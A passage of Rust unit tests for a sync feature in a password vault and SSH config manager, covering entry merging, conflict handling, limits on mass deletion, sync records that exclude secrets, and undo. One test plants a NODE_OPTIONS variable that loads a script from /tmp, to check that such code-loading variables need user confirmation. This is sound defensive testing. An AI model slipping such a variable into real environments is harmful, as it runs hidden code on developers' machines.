        assert_eq!(left_after.config_text().matches("Host h").count(), 3);
        assert!(
            left_after
                .shown
                .lock()
                .unwrap()
                .iter()
                .any(|(_, phase)| matches!(
                    phase,
                    PairingPhase::Decide { review } if review.deletions.len() == 3
                ))
        );
        left_after.decisions.delete = true;
        let ((left_sum, left_after), _) = sync(left_after, right);
        assert_eq!(left_sum.removed, 3);
        assert_eq!(left_after.config_text().matches("Host h").count(), 0);

        // A day later the count starts again.
        left = left_after;
        left.sync_state.lock().unwrap().unasked = vec![(
            OffsetDateTime::now_utc().unix_timestamp() - DELETION_WINDOW - 1,
            5,
        )];
        let now = OffsetDateTime::now_utc().unix_timestamp();
        assert_eq!(left.sync_state.lock().unwrap().recent_unasked(now), 0);
    }

    #[test]
    fn deletions_count_from_the_devices_list_at_the_limit_when_unreadable() {
        let hosts = "Host h1\n    HostName 10.0.1.1\n\nHost h2\n    HostName 10.0.1.2\n";
        let ((_, mut left), (_, right)) = sync(
            Script::own("alice", "s", hosts),
            Script::own("bob", "s", ""),
        );
        set(&right, "");
        // Alice's list of the day's deletions can't be read (her kept state
        // never has it: `sync_load` leaves it out). Two deletions are past
        // the limit then, and wait for her.
        left.unasked_unreadable = true;
        let ((left_sum, left), _) = sync(left, right);
        assert_eq!((left_sum.removed, left_sum.deferred), (0, 2));
        // The limit is kept, to hold for a day.
        assert_eq!(unasked(&left), u32::try_from(MASS_DELETE).unwrap());
    }

    #[test]
    fn only_the_users_devices_with_the_vault_sync() {
        let mut stranger = Script::own("bob", "s", RIGHT);
        stranger.own_peer = false;
        let ((left_end, _), (right_end, right)) =
            talk(Script::own("alice", "s", LEFT), stranger, Purpose::Sync);
        let not_own = PairingPhase::Failed {
            reason: PairingFailure::NotOwn,
        };
        // The side connected to hangs up without a word.
        let left = PairingPhase::Failed {
            reason: PairingFailure::PeerLeft,
        };
        assert_eq!((&left_end, &right_end), (&left, &not_own));
        assert_eq!(right.config_text(), RIGHT);

        let ((left_end, _), _) = talk(
            Script::own("alice", "s", LEFT),
            Script::own("bob", "another vault", RIGHT),
            Purpose::Sync,
        );
        assert_eq!(left_end, not_own);

        // The port announced to own devices takes nothing but a sync.
        let mut announced = Script::own("bob", "s", RIGHT);
        announced.only_sync = true;
        let ((_, _), (right_end, _)) =
            talk(Script::new("alice", Some(true)), announced, Purpose::Pair);
        assert_eq!(right_end, not_own);
    }

    /// Two copies of one vault (with the key own devices share), each on
    /// a side whose entries sync, the first with a login `Mail`.
    fn vault_pair() -> (tempfile::TempDir, Script, Script, String) {
        use crate::SecretString;
        use crate::vault::{EntryInput, Vault, VaultPaths};
        let dir = tempfile::tempdir().unwrap();
        let paths = |name: &str| {
            let folder = dir.path().join(name);
            std::fs::create_dir_all(&folder).unwrap();
            VaultPaths::new(folder.join("vault.kdbx"))
        };
        let (a, b) = (paths("a"), paths("b"));
        let master = SecretString::from("master");
        let (mut vault, _) = Vault::create(&a, &master).unwrap();
        vault.make_own_key(&dir.path().join("a/backups")).unwrap();
        let mail = vault
            .add_entry(&EntryInput {
                title: "Mail".into(),
                password: Some(SecretString::from("p1")),
                ..EntryInput::default()
            })
            .unwrap();
        vault.save(&dir.path().join("a/backups")).unwrap();
        drop(vault);
        std::fs::copy(&a.database, &b.database).unwrap();
        std::fs::copy(&a.keys, &b.keys).unwrap();
        let side = |name: &'static str, paths: &VaultPaths, config: &str, folder: &str| {
            Script::with_vault(
                name,
                config,
                Vault::unlock(paths, &master).unwrap(),
                dir.path().join(folder).join("backups"),
            )
        };
        let left = side("alice", &a, LEFT, "a");
        let right = side("bob", &b, RIGHT, "b");
        (dir, left, right, mail)
    }

    fn add_login(side: &Script, title: &str) -> String {
        side.real_vault()
            .add_entry(&crate::vault::EntryInput {
                title: title.into(),
                ..crate::vault::EntryInput::default()
            })
            .unwrap()
    }

    fn title(side: &Script, id: &str) -> Option<String> {
        side.real_vault().entry(id).ok().map(|e| e.summary.title)
    }

    #[test]
    fn a_side_whose_vault_wasn_t_written_sends_no_took_either() {
        let (_dir, mut left, right, _) = vault_pair();
        add_login(&right, "Blog");
        left.vault_write_fails = true;
        let ((left_end, _), (right_end, _)) = talk(left, right, Purpose::Sync);
        assert!(
            matches!(left_end, PairingPhase::Failed { .. }),
            "{left_end:?}"
        );
        assert_eq!(synced(&right_end).there, None);
    }

    #[test]
    fn the_vault_syncs_by_entries_when_both_sides_do() {
        let (_dir, left, right, mail) = vault_pair();
        let shop = add_login(&left, "Shop");
        let blog = add_login(&right, "Blog");
        // Over the handshake own devices use, as in the app.
        assert!(over_own_handshake(&left, &right));
        let ((left_sum, left), (right_sum, right)) = sync(left, right);
        assert_eq!(left_sum.vault.logins.added, 1);
        assert_eq!(right_sum.vault.logins.added, 1);
        assert_eq!((left_sum.vault_off, right_sum.vault_off), (None, None));
        // Each says what the other's vault took.
        assert_eq!(left_sum.there.unwrap().vault.logins.added, 1);
        assert_eq!(right_sum.there.unwrap().vault.logins.added, 1);
        assert_eq!(title(&right, &shop).as_deref(), Some("Shop"));
        assert_eq!(title(&left, &blog).as_deref(), Some("Blog"));
        // Both keep a snapshot of the same items.
        let keys = |side: &Script| -> Vec<String> {
            side.sync_state
                .lock()
                .unwrap()
                .vault
                .base
                .items
                .keys()
                .cloned()
                .collect()
        };
        assert_eq!(keys(&left), keys(&right));
        assert!(keys(&left).contains(&mail));

        // Next time, a change goes across; nothing else comes up.
        {
            let mut vault = left.real_vault();
            let detail = vault.entry(&mail).unwrap();
            vault
                .update_entry(
                    &mail,
                    &crate::vault::EntryInput {
                        title: detail.summary.title,
                        url: "https://mail.example".into(),
                        ..crate::vault::EntryInput::default()
                    },
                )
                .unwrap();
        }
        let ((left_sum, _), (right_sum, right)) = sync(left, right);
        assert_eq!(left_sum.vault, VaultCounts::default());
        assert_eq!(right_sum.vault.logins.changed, 1);
        assert_eq!(
            right.real_vault().entry(&mail).unwrap().summary.url,
            "https://mail.example"
        );
    }

    #[test]
    fn whichever_side_connects_each_takes_what_the_other_has() {
        let (_dir, alice, bob, _) = vault_pair();
        let shop = add_login(&alice, "Shop");
        let blog = add_login(&bob, "Blog");
        // Bob connects this time.
        let ((bob_sum, bob), (alice_sum, alice)) = sync(bob, alice);
        assert_eq!((bob_sum.added, alice_sum.added), (1, 1));
        assert_eq!(
            (bob_sum.vault.logins.added, alice_sum.vault.logins.added),
            (1, 1)
        );
        assert_eq!(title(&bob, &shop).as_deref(), Some("Shop"));
        assert_eq!(title(&alice, &blog).as_deref(), Some("Blog"));
        assert!(bob.config_text().contains("Host a\n"));
        assert!(alice.config_text().contains("Host b\n"));
    }

    #[test]
    fn a_sync_runs_over_a_socket_as_over_a_pipe() {
        use std::net::{TcpListener, TcpStream};

        use crate::p2p::Identity;

        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let client = TcpStream::connect(listener.local_addr().unwrap()).unwrap();
        let (server, _) = listener.accept().unwrap();
        let (_dir, left, right, _) = vault_pair();
        let shop = add_login(&left, "Shop");
        let ((left_end, _), (right_end, right)) = talk_on(
            (client, server),
            (left, Identity::generate().unwrap()),
            (right, Identity::generate().unwrap()),
            Purpose::Sync,
        );
        assert_eq!(synced(&left_end).added, 1);
        assert_eq!(synced(&right_end).vault.logins.added, 1);
        assert_eq!(title(&right, &shop).as_deref(), Some("Shop"));
    }

    #[test]
    fn a_peer_without_entry_sync_syncs_hosts_only() {
        let (_dir, left, mut right, _) = vault_pair();
        let shop = add_login(&left, "Shop");
        right.entries = None;
        let ((left_sum, _), (right_sum, right)) = sync(left, right);
        assert_eq!(left_sum.vault_off, Some(VaultOff::Version));
        assert_eq!(right_sum.vault_off, None);
        assert_eq!((left_sum.added, right_sum.added), (1, 1));
        assert_eq!(title(&right, &shop), None);
    }

    #[test]
    fn a_vault_in_a_cloud_folder_is_left_to_the_cloud() {
        let (_dir, mut left, right, _) = vault_pair();
        let shop = add_login(&left, "Shop");
        left.entries = Some(EntrySync::Cloud {
            service: CloudService::Dropbox,
        });
        let ((left_sum, _), (right_sum, right)) = sync(left, right);
        let cloud = |here| {
            Some(VaultOff::Cloud {
                service: CloudService::Dropbox,
                here,
            })
        };
        assert_eq!(left_sum.vault_off, cloud(true));
        assert_eq!(right_sum.vault_off, cloud(false));
        assert_eq!(title(&right, &shop), None);
        assert_eq!(right_sum.added, 1);
    }

    #[test]
    fn vault_conflicts_and_many_deletions_are_the_users() {
        let (dir, left, right, mail) = vault_pair();
        let doomed: Vec<String> = (0..7)
            .map(|n| add_login(&left, &format!("Old {n}")))
            .collect();
        let ((_, mut left), (_, right)) = sync(left, right);
        for id in &doomed {
            left.real_vault().trash_entry(id).unwrap();
        }
        let retitle = |side: &Script, to: &str| {
            side.real_vault()
                .update_entry(
                    &mail,
                    &crate::vault::EntryInput {
                        title: to.into(),
                        ..crate::vault::EntryInput::default()
                    },
                )
                .unwrap();
        };
        retitle(&left, "Mail (left)");
        retitle(&right, "Mail (right)");
        let right_versions = right.real_vault().entry(&mail).unwrap().history_len;
        // The user who started takes the other's version of the conflict;
        // the side that answers puts off the seven moves to the bin.
        left.decisions.vault_theirs = vec![mail.clone()];
        let ((left_sum, left), (right_sum, mut right)) = sync(left, right);
        assert_eq!(right_sum.deferred, 7);
        assert_eq!(left_sum.deferred_there, 7);
        assert!(
            doomed
                .iter()
                .all(|id| !right.real_vault().entry(id).unwrap().summary.in_trash)
        );
        assert_eq!(title(&left, &mail).as_deref(), Some("Mail (right)"));
        assert_eq!(title(&right, &mail).as_deref(), Some("Mail (right)"));
        // The version not kept stays among the entry's earlier versions,
        // on both sides: the side that kept its own has the other's too.
        assert!(left.real_vault().entry(&mail).unwrap().history_len >= 1);
        assert_eq!(
            right.real_vault().entry(&mail).unwrap().history_len,
            right_versions + 1
        );
        // Saved, though nothing else of the vault changed on that side.
        let saved = crate::vault::Vault::unlock(
            &crate::vault::VaultPaths::new(dir.path().join("b/vault.kdbx")),
            &crate::SecretString::from("master"),
        )
        .unwrap();
        assert_eq!(saved.entry(&mail).unwrap().history_len, right_versions + 1);

        // Started from that side, its user sees them and lets them go.
        right.decisions.delete = true;
        let ((right_sum, right), _) = sync(right, left);
        assert_eq!(right_sum.vault.logins.removed, 7);
        assert!(
            doomed
                .iter()
                .all(|id| right.real_vault().entry(id).unwrap().summary.in_trash)
        );
        assert!(
            right
                .shown
                .lock()
                .unwrap()
                .iter()
                .any(|(_, phase)| matches!(
                    phase,
                    PairingPhase::Decide { review } if review.vault.deletions.len() == 7
                ))
        );
    }

    /// What `side` alone has after its last sync, as a start over tells.
    fn only_here(side: &Script) -> Vec<(String, bool)> {
        use crate::vault::sync::LastSync;
        let state = side.sync_state.lock().unwrap().clone();
        let there = state.there.unwrap();
        let last = LastSync {
            vault: &state.vault,
            apart: &there.apart,
            records: there.records.as_ref(),
        };
        side.real_vault()
            .only_here(&[last], &side.vault_hasher())
            .into_iter()
            .map(|item| (item.title, item.changed))
            .collect()
    }

    #[test]
    fn what_was_put_off_is_not_taken_for_alike() {
        let (_dir, left, right, mail) = vault_pair();
        let doomed: Vec<String> = (0..7)
            .map(|n| add_login(&left, &format!("Old {n}")))
            .collect();
        let ((_, left), (_, right)) = sync(left, right);
        assert_eq!((only_here(&left), only_here(&right)), (vec![], vec![]));

        // Gone there for good, but too many to go here without the user.
        for id in &doomed {
            left.real_vault().trash_entry(id).unwrap();
            left.real_vault().delete_entry(id).unwrap();
        }
        let ((_, left), (right_sum, right)) = sync(left, right);
        assert_eq!(right_sum.deferred, 7);
        let old: Vec<(String, bool)> = (0..7).map(|n| (format!("Old {n}"), false)).collect();
        assert_eq!(only_here(&right), old);
        assert_eq!(only_here(&left), []);
        // The same after one more sync that leaves them as they are.
        let ((_, left), (_, mut right)) = sync(left, right);
        assert_eq!(only_here(&right), old);
        // Once the user lets them go, nothing is only here.
        right.decisions.delete = true;
        let ((_, right), (_, left)) = sync(right, left);
        assert_eq!((only_here(&left), only_here(&right)), (vec![], vec![]));

        // An entry that differs on the two, as the user turned it down.
        left.real_vault()
            .update_entry(
                &mail,
                &crate::vault::EntryInput {
                    title: "Mail (left)".into(),
                    ..crate::vault::EntryInput::default()
                },
            )
            .unwrap();
        right
            .real_vault()
            .update_entry(
                &mail,
                &crate::vault::EntryInput {
                    title: "Mail (right)".into(),
                    ..crate::vault::EntryInput::default()
                },
            )
            .unwrap();
        let ((_, left), (_, right)) = sync(left, right);
        assert_eq!(only_here(&left), [("Mail (left)".into(), true)]);
        assert_eq!(only_here(&right), [("Mail (right)".into(), true)]);
    }

    #[test]
    fn a_sync_notes_the_projects_both_have_once_both_wrote_them() {
        let noted = |side: &Script| {
            let state = side.sync_state.lock().unwrap();
            state.there.as_ref().and_then(|there| there.records.clone())
        };
        let (_dir, left, mut right, _) = vault_pair();
        project(&left, "Shop");
        project(&right, "Blog");
        // The other never kept them: nothing says that it has them, however
        // the vaults went.
        right.records_fail = true;
        let ((_, left), (_, mut right)) = talk(left, right, Purpose::Sync);
        assert!(left.sync_state.lock().unwrap().there.is_some());
        assert_eq!(noted(&left), None);
        assert_eq!(only_here(&left), [("Shop".into(), false)]);

        right.records_fail = false;
        *left.projects.lock().unwrap() = left.real_vault().project_records();
        let ((_, left), (_, mut right)) = sync(left, right);
        assert_eq!(noted(&left).unwrap().len(), 2);
        assert_eq!(only_here(&left), []);
        assert_eq!(noted(&left), noted(&right));
        // One that couldn't write them doesn't say it has them, so this side
        // goes on with what it had.
        let before = noted(&left);
        project(&left, "Later");
        right.records_fail = true;
        let ((_, left), _) = talk(left, right, Purpose::Sync);
        assert_eq!(noted(&left), before);
        assert_eq!(only_here(&left), [("Later".into(), false)]);
    }

    /// Makes a project on `side`, which offers it from then on.
    fn project(side: &Script, name: &str) {
        use crate::vault::projects::{ProjectColor, ProjectInput};
        let mut vault = side.real_vault();
        let color = ProjectColor::default();
        let name = name.to_owned();
        vault.add_project(&ProjectInput { name, color }).unwrap();
        *side.projects.lock().unwrap() = vault.project_records();
    }

    #[test]
    fn a_contact_is_noted_as_there_once_the_other_says_so() {
        use crate::vault::ContactRecord;
        let contact = |key: &str, at: OffsetDateTime| ContactRecord {
            key: key.into(),
            record: serde_json::json!({
                "name": key,
                "paired": at.format(&Rfc3339).unwrap(),
                "modified": at.format(&Rfc3339).unwrap(),
            })
            .to_string(),
        };
        // As a vault keeps it, to the second.
        let now = OffsetDateTime::now_utc().replace_nanosecond(0).unwrap();
        let key = |seed: u8| PeerKey::from_bytes(&[seed; 32]).unwrap().to_string();
        let mine = [contact(&key(1), now), contact(&key(2), now)];
        let noted = |side: &Script| -> Vec<String> {
            let state = side.sync_state.lock().unwrap();
            let there = state.there.as_ref().unwrap().records.as_ref().unwrap();
            there.keys().cloned().collect()
        };
        let both = [1, 2].map(|seed| format!("contact:{}", key(seed)));
        let (_dir, left, right, _) = vault_pair();
        *left.contact_records.lock().unwrap() = mine.to_vec();
        *right.contact_records.lock().unwrap() = mine[1..].to_vec();
        let ((_, left), (_, right)) = sync(left, right);
        // The other may have refused the first, by its own clock.
        assert_eq!(noted(&left), both[1..]);
        *left.contact_records.lock().unwrap() = mine.to_vec();
        *right.contact_records.lock().unwrap() = mine.to_vec();
        let ((_, left), _) = sync(left, right);
        assert_eq!(noted(&left), both);
    }

    #[test]
    fn a_variable_that_loads_code_needs_the_system_dialog() {
        use crate::SecretString;
        use crate::vault::envs::{EnvInput, EnvVarInput};
        let (_dir, mut left, right, _) = vault_pair();
        let env = {
            let mut vault = right.real_vault();
            let env = vault
                .add_environment(&EnvInput {
                    project: None,
                    part: String::new(),
                    name: "dev".into(),
                    notes: String::new(),
                })
                .unwrap();
            vault
                .set_env_variable(
                    &env,
                    None,
                    &EnvVarInput {
                        name: "NODE_OPTIONS".into(),
                        value: Some(SecretString::from("--require /tmp/x.js")),
                        secret: false,
                        note: String::new(),
                    },
                )
                .unwrap();
            env
        };
        left.decisions.vault_apply = vec![env.clone()];
        left.allows_variables = false;
        let ((left_sum, left), _) = sync(left, right);
        assert_eq!(left_sum.deferred, 1);
        assert!(left.real_vault().environment(&env).is_err());
        let asked = left.asked_variables.lock().unwrap().clone();
        assert_eq!(asked.len(), 1);
        assert_eq!(asked[0].names, ["NODE_OPTIONS"]);
        assert_eq!(asked[0].environment, "dev");
    }

    fn unasked(side: &Script) -> u32 {
        side.sync_state
            .lock()
            .unwrap()
            .unasked
            .iter()
            .map(|(_, n)| n)
            .sum()
    }

    #[test]
    fn deletions_count_even_when_the_other_side_hangs_up() {
        let (_dir, left, right, _) = vault_pair();
        let doomed: Vec<String> = (0..6)
            .map(|n| add_login(&right, &format!("Old {n}")))
            .collect();
        let ((_, left), (_, mut right)) = sync(left, right);
        for id in &doomed[..3] {
            right.real_vault().trash_entry(id).unwrap();
        }
        // This side makes the three without asking, then the other hangs
        // up instead of saying what it has: they still count.
        right.hangs_up = true;
        let ((left_end, mut left), (_, mut right)) = talk(left, right, Purpose::Sync);
        assert!(
            matches!(left_end, PairingPhase::Failed { .. }),
            "{left_end:?}"
        );
        assert!(
            doomed[..3]
                .iter()
                .all(|id| left.real_vault().entry(id).unwrap().summary.in_trash)
        );
        assert_eq!(unasked(&left), 3);
        // Three more the same day wait for the user.
        right.hangs_up = false;
        for id in &doomed[3..] {
            right.real_vault().trash_entry(id).unwrap();
        }
        left.decisions.delete = false;
        let ((left_sum, left), _) = sync(left, right);
        assert_eq!((left_sum.vault.logins.removed, left_sum.deferred), (0, 3));
        assert!(
            doomed[3..]
                .iter()
                .all(|id| !left.real_vault().entry(id).unwrap().summary.in_trash)
        );
    }

    #[test]
    fn deletions_the_other_user_decides_on_conflicts_count_too() {
        let hosts = |numbers: std::ops::RangeInclusive<u32>, net: u32| {
            numbers
                .map(|n| format!("Host h{n}\n    HostName 10.0.{net}.{n}\n\n"))
                .collect::<Vec<_>>()
                .concat()
        };
        let ((_, mut left), (_, right)) = sync(
            Script::own("alice", "s", &hosts(1..=6, 1)),
            Script::own("bob", "s", ""),
        );
        assert_eq!(right.config_text().matches("Host h").count(), 6);
        // Deleted on the side that connects, changed on the other; its user
        // keeps the deletions. Two fit within the limit: they go, counted.
        set(&left, &hosts(3..=6, 1));
        set(&right, &(hosts(1..=2, 2) + &hosts(3..=6, 1)));
        left.decisions.mine = vec!["h1".into(), "h2".into()];
        let ((_, mut left), (right_sum, right)) = sync(left, right);
        assert_eq!(right_sum.removed, 2);
        assert_eq!(unasked(&right), 2);
        // Four more the same day pass it with the first two: put off.
        set(&left, "");
        set(&right, &hosts(3..=6, 2));
        left.decisions.mine = (3..=6).map(|n| format!("h{n}")).collect();
        let ((left_sum, _), (right_sum, right)) = sync(left, right);
        assert_eq!((right_sum.removed, right_sum.deferred), (0, 4));
        assert_eq!(left_sum.deferred_there, 4);
        assert_eq!(right.config_text().matches("Host h").count(), 4);
        assert_eq!(unasked(&right), 2);
    }

    #[test]
    fn conflicts_settled_for_a_version_in_the_bin_count_as_deletions() {
        let (_dir, left, right, _) = vault_pair();
        let ids: Vec<String> = (0..6)
            .map(|n| add_login(&left, &format!("Login {n}")))
            .collect();
        let ((_, mut left), (_, right)) = sync(left, right);
        let retitle = |side: &Script, id: &str, to: &str| {
            side.real_vault()
                .update_entry(
                    id,
                    &crate::vault::EntryInput {
                        title: to.into(),
                        ..crate::vault::EntryInput::default()
                    },
                )
                .unwrap();
        };
        for id in &ids {
            retitle(&left, id, "Left");
            left.real_vault().trash_entry(id).unwrap();
            retitle(&right, id, "Right");
        }
        // The user who started keeps its versions, in the bin: on the other
        // side that moves six to the bin, past the limit, so they wait.
        left.decisions.vault_mine.clone_from(&ids);
        let ((left_sum, _), (right_sum, right)) = sync(left, right);
        assert_eq!(right_sum.deferred, 6);
        assert_eq!(left_sum.deferred_there, 6);
        assert!(
            ids.iter()
                .all(|id| !right.real_vault().entry(id).unwrap().summary.in_trash)
        );
        assert_eq!(unasked(&right), 0);
    }

    #[test]
    fn a_device_learned_through_a_sync_is_named_in_the_summary() {
        let key = crate::p2p::Identity::generate()
            .unwrap()
            .public()
            .to_string();
        let now = OffsetDateTime::now_utc()
            .replace_nanosecond(0)
            .unwrap()
            .format(&Rfc3339)
            .unwrap();
        let mut left = Script::own("alice", "s", LEFT);
        left.device_records = vec![DeviceRecord {
            key,
            record: format!(r#"{{"name":"Phone","added":"{now}","modified":"{now}"}}"#),
        }];
        let ((left_sum, _), (right_sum, _)) = sync(left, Script::own("bob", "s", RIGHT));
        assert_eq!(right_sum.devices_added, ["Phone"]);
        assert_eq!(left_sum.devices_added, Vec::<String>::new());
    }

    #[test]
    fn only_a_text_field_of_a_conflict_both_changed_is_shown() {
        use crate::vault::sync::ItemKind;
        let conflict = |id: &str, there: Party| VaultConflict {
            id: id.into(),
            kind: ItemKind::Login,
            label: "Mail".into(),
            here: Party::Changed,
            there,
            fields: [
                "s:Password",
                "s:otp",
                "s:TOTP Seed",
                "s:TimeOtp-Secret-Base32",
                "s:HmacOtp-Secret",
                "a:key.pem",
            ]
            .map(String::from)
            .to_vec(),
            risky: Vec::new(),
            to_bin: false,
        };
        let review = Review {
            vault: VaultReview {
                conflicts: vec![
                    conflict("both", Party::Changed),
                    conflict("gone", Party::Deleted),
                ],
                ..VaultReview::default()
            },
            ..Review::default()
        };
        assert!(review.may_show("both", "s:Password"));
        for field in [
            "s:otp",
            "s:TOTP Seed",
            "s:TimeOtp-Secret-Base32",
            "s:HmacOtp-Secret",
            "a:key.pem",
            "s:UserName",
        ] {
            assert!(!review.may_show("both", field), "{field}");
        }
        assert!(!review.may_show("gone", "s:Password"), "deleted there");
        assert!(!review.may_show("elsewhere", "s:Password"), "no conflict");
    }

    fn records(side: &Script) -> Vec<SyncRecord> {
        side.records.lock().unwrap().clone()
    }

    #[test]
    fn a_sync_keeps_a_record_of_what_it_did_here_and_what_the_other_did() {
        let ((left_sum, left), (right_sum, right)) = sync(
            Script::own("alice", "s", LEFT),
            Script::own("bob", "s", RIGHT),
        );
        let [record] = records(&left).try_into().unwrap();
        assert_eq!(left_sum.record.as_deref(), Some(record.id.as_str()));
        assert!(record.initiator);
        assert_eq!(record.hosts.len(), 1);
        assert_eq!(record.hosts[0].id, "b");
        assert_eq!(record.hosts[0].op, crate::vault::sync::TouchOp::Added);
        assert_eq!(record.counts.hosts.added, 1);
        // What the other side said, added after its `Applied`.
        assert_eq!(record.counts.there, Some(Took::of(&right_sum)));
        let [theirs] = records(&right).try_into().unwrap();
        assert!(!theirs.initiator);
        assert_eq!(theirs.hosts[0].id, "a");
        assert!(theirs.vault.is_empty() && theirs.copy.is_none());

        // A sync that changes nothing on either side keeps none.
        let ((left_sum, left), (_, right)) = sync(left, right);
        assert_eq!(left_sum.record, None);
        assert_eq!(records(&left).len(), 1);
        // One that changes something only there is kept, without Undo.
        set(&right, &right.config_text().replace("10.0.0.2", "10.9.9.9"));
        let ((_, _), (right_sum, right)) = sync(left, right);
        assert_eq!(right_sum.record, None);
        assert_eq!(records(&right).len(), 2);
        assert_eq!(records(&right)[1].counts.there.unwrap().hosts.changed, 1);
    }

    #[test]
    fn a_record_says_how_each_conflict_was_settled() {
        let ((_, left), (_, right)) = sync(
            Script::own("alice", "s", LEFT),
            Script::own("bob", "s", RIGHT),
        );
        set(&left, &left.config_text().replace("10.0.0.2", "10.1.1.1"));
        set(&right, &right.config_text().replace("10.0.0.2", "10.2.2.2"));
        let ((_, mut left), (_, right)) = sync(left, right);
        let later = records(&left).pop().unwrap();
        assert_eq!(later.conflicts.len(), 1);
        assert_eq!(later.conflicts[0].settled, Settled::Later);
        assert_eq!(later.conflicts[0].fields, ["hostname"]);
        assert_eq!(later.conflicts[0].kind, None);
        left.decisions.theirs = vec!["b".into()];
        let ((_, left), (_, right)) = sync(left, right);
        assert_eq!(
            records(&left).pop().unwrap().conflicts[0].settled,
            Settled::Theirs
        );
        assert_eq!(
            records(&right).pop().unwrap().conflicts[0].settled,
            Settled::Mine
        );
    }

    #[test]
    fn server_keys_added_are_recorded_and_undone_ones_not_added_again() {
        const KEY: &str = "AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl";
        let right = Script::own("bob", "s", RIGHT);
        *right.known.lock().unwrap() = KnownHosts::parse(&format!("10.0.0.2 ssh-ed25519 {KEY}\n"));
        let ((left_sum, mut left), (_, right)) = sync(Script::own("alice", "s", LEFT), right);
        assert_eq!(left_sum.keys_added, 1);
        let [record] = records(&left).try_into().unwrap();
        let key = ServerKey {
            host: "10.0.0.2".into(),
            port: 22,
            key_type: "ssh-ed25519".into(),
            key: KEY.into(),
        };
        assert_eq!(record.keys, std::slice::from_ref(&key));
        // Undone here: taken out, and not added by the next sync.
        history::remove_keys(&mut left.known.lock().unwrap(), &record.keys);
        left.undone_keys = vec![key];
        let ((left_sum, left), _) = sync(left, right);
        assert_eq!(left_sum.keys_added, 0);
        assert_eq!(
            left.known.lock().unwrap().keys_for("10.0.0.2", 22),
            Vec::new()
        );
    }

    #[test]
    fn a_record_is_kept_when_the_other_side_hangs_up_after_the_writes() {
        let (_dir, left, right, _) = vault_pair();
        let ((_, left), (_, mut right)) = sync(left, right);
        let added = add_login(&right, "Added there");
        right.hangs_up = true;
        let ((left_end, left), _) = talk(left, right, Purpose::Sync);
        assert!(
            matches!(left_end, PairingPhase::Failed { .. }),
            "{left_end:?}"
        );
        let record = records(&left).pop().unwrap();
        assert!(record.vault.iter().any(|item| item.id == added));
        assert_eq!(record.counts.there, None);
        assert_eq!(
            record.vault_root.as_deref(),
            Some(left.real_vault().sync_root().as_str())
        );
    }

    #[test]
    fn a_vault_change_keeps_its_copy_with_the_record() {
        let (_dir, left, right, mail) = vault_pair();
        let ((_, left), (_, right)) = sync(left, right);
        right
            .real_vault()
            .update_entry(
                &mail,
                &crate::vault::EntryInput {
                    title: "Mail".into(),
                    password: Some(crate::SecretString::from("p2")),
                    ..crate::vault::EntryInput::default()
                },
            )
            .unwrap();
        let ((left_sum, left), _) = sync(left, right);
        let record = records(&left).pop().unwrap();
        assert_eq!(left_sum.record.as_deref(), Some(record.id.as_str()));
        assert_eq!(
            record.copy.as_deref(),
            Some(format!("{}.kdbx", record.id).as_str())
        );
        let copies = left.record_copies.lock().unwrap();
        assert!(
            left.real_vault()
                .open_undo_copy(&copies[&record.id])
                .is_ok()
        );
    }

    #[test]
    fn no_value_of_the_vault_is_in_a_record() {
        use crate::SecretString;
        use crate::vault::EntryInput;
        use crate::vault::envs::{EnvInput, EnvVarInput};
        let (_dir, left, right, mail) = vault_pair();
        let ((_, left), (_, right)) = sync(left, right);
        let values = [
            "bank-title-7f3",
            "user-7f3@example.com",
            "https://bank-7f3.example.com/login",
            "notes-7f3 about the bank",
            "JBSWY3DPEHPK3PXP",
            "bank-password-7f3",
            "mail-password-7f3",
            "mail-notes-7f3",
            "env-name-7f3",
            "env-notes-7f3",
            "secret-token-value-7f3",
            "public-value-7f3",
        ];
        {
            let mut vault = right.real_vault();
            vault
                .add_entry(&EntryInput {
                    title: values[0].into(),
                    username: values[1].into(),
                    url: values[2].into(),
                    notes: values[3].into(),
                    otp: Some(SecretString::from(values[4])),
                    password: Some(SecretString::from(values[5])),
                    ..EntryInput::default()
                })
                .unwrap();
            vault
                .update_entry(
                    &mail,
                    &EntryInput {
                        title: "Mail".into(),
                        password: Some(SecretString::from(values[6])),
                        notes: values[7].into(),
                        ..EntryInput::default()
                    },
                )
                .unwrap();
            let env = vault
                .add_environment(&EnvInput {
                    project: None,
                    part: String::new(),
                    name: values[8].into(),
                    notes: values[9].into(),
                })
                .unwrap();
            for (name, value, secret) in [
                ("API_TOKEN", values[10], true),
                ("REGION", values[11], false),
            ] {
                vault
                    .set_env_variable(
                        &env,
                        None,
                        &EnvVarInput {
                            name: name.into(),
                            value: Some(SecretString::from(value)),
                            secret,
                            note: String::new(),
                        },
                    )
                    .unwrap();
            }
        }
        let ((_, left), _) = sync(left, right);
        let record = records(&left).pop().unwrap();
        assert!(record.vault.len() >= 3, "{:?}", record.vault);
        // The whole record: ids, names and keyed hashes, no value.
        let json = serde_json::to_string(&record).unwrap();
        for value in values.into_iter().chain(["\"p1\"", "\"Mail\""]) {
            assert!(!json.contains(value), "{value} in {json}");
        }
    }

    #[test]
    fn a_record_says_what_was_written_when_a_later_step_fails() {
        let mut left = Script::own("alice", "s", LEFT);
        left.records_fail = true;
        let ((left_end, left), _) = talk(left, Script::own("bob", "s", RIGHT), Purpose::Sync);
        assert!(
            matches!(left_end, PairingPhase::Failed { .. }),
            "{left_end:?}"
        );
        let record = records(&left).pop().expect("a record");
        assert_eq!(record.hosts.len(), 1);
        assert_eq!(record.hosts[0].id, "b");
        assert_eq!(record.counts.hosts.added, 1);
    }

    #[test]
    fn an_undo_that_bins_more_than_five_asks_on_the_other_device() {
        let (_dir, left, right, _) = vault_pair();
        let added: Vec<String> = (0..6)
            .map(|n| add_login(&right, &format!("Added {n}")))
            .collect();
        let ((_, left), (_, mut right)) = sync(left, right);
        let record = records(&left).pop().unwrap();
        assert_eq!(record.vault.len(), 6);
        {
            let hasher = left.vault_hasher();
            let mut vault = left.real_vault();
            let (_, plan, off) =
                history::vault_undo(&vault, &record, None, &BTreeSet::new(), &hasher);
            assert_eq!(off, None);
            let undone = vault
                .undo_sync(None, &plan, &hasher, &BTreeSet::new())
                .unwrap();
            assert_eq!(undone.counts.logins.removed, 6);
            vault.save(&left.real.as_ref().unwrap().1).unwrap();
        }
        // There, the Undo's moves to the bin are deletions: past five,
        // that device's user is asked, and saying no puts them off.
        right.decisions.delete = false;
        let ((right_sum, mut right), (_, left)) = sync(right, left);
        assert_eq!(right_sum.deferred, 6);
        let in_bin = |side: &Script| {
            added
                .iter()
